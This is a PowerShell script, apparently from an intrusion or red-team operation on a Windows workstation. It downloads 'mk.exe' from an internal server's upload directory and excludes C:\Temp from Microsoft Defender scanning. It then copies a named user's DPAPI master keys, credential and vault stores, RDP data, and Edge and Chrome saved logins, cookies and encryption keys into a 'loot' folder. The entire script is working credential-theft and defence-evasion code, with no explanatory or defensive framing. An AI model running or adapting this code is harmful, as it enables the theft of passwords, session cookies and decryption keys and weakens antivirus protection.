$ErrorActionPreference='SilentlyContinue'
$L='C:\Temp\loot\ws03'; New-Item -ItemType Directory -Force $L | Out-Null
$U='C:\Users\d.okafor'
"=== REACH"; (Test-NetConnection -ComputerName 10.10.1.20 -Port 80 -InformationLevel Quiet)
New-Item -ItemType Directory -Force C:\Temp | Out-Null
if(-not(Test-Path C:\Temp\mk.exe)){ try{ Invoke-WebRequest -UseBasicParsing 'http://10.10.1.20/uploads/kyc/CUS-777777/mk.exe' -OutFile C:\Temp\mk.exe }catch{ "dlfail" } }
Add-MpPreference -ExclusionPath 'C:\Temp' -EA 0
$S='S-1-5-21-2125119760-3374649821-188723107-1120'
$dirs=@("$U\AppData\Roaming\Microsoft\Protect\$S","$U\AppData\Roaming\Microsoft\Credentials","$U\AppData\Local\Microsoft\Credentials","$U\AppData\Local\Microsoft\Vault","$U\AppData\Roaming\Microsoft\Vault","$U\AppData\Local\Microsoft\OneDrive\settings","$U\AppData\Local\Microsoft\Terminal Server Client","$U\AppData\Roaming\Microsoft\Windows\Recent\AutomaticDestinations")
foreach($d in $dirs){ if(Test-Path $d){ $n=($d -replace '[:\\]','_'); robocopy $d "$L\$n" /E /R:1 /W:1 /NFL /NDL /NP /NJH /NJS | Out-Null } }
$files=@("$U\AppData\Local\Microsoft\Edge\User Data\Local State","$U\AppData\Local\Microsoft\Edge\User Data\Default\Login Data","$U\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies","$U\AppData\Local\Microsoft\Edge\User Data\Default\Preferences","$U\AppData\Local\Microsoft\Edge\User Data\Default\Web Data","$U\AppData\Local\Google\Chrome\User Data\Local State","$U\AppData\Local\Google\Chrome\User Data\Default\Login Data","$U\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies","$U\NTUSER.DAT")
foreach($f in $files){ if(Test-Path $f){ $n=($f -replace '[:\\]','_'); Copy-Item -Force -LiteralPath $f -Destination "$L\$n" } }
"=== CORE"; Get-ChildItem $L -File | % { "$($_.Length)|$($_.Name)" }
"=== DIRS"; Get-ChildItem $L -Directory | % { $_.Name }
"=== PROT"; Get-ChildItem "$L" -Recurse -File | ? { $_.FullName -match 'Protect_|Credential|Vault' } | % { "$($_.Length)|$($_.Name)" }
